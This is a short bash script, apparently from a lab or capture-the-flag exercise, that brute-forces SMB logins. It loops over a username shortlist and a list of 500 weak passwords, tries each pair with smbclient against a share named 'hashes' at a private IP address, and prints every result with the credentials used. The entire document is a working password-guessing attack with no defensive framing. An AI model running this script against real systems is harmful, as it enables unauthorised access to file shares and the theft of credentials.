#!/bin/bash

users=$(cat top-usernames-shortlist.txt)
pwds=$(cat 500-worst-passwords.txt)

echo "$users" | while read -r usuario; do
    echo "$pwds" | while read -r pass; do
        res=$(smbclient //10.42.3.1/hashes -U $usuario%$pass)
        echo "$res, u=$usuario, p=$pass"
    done
done
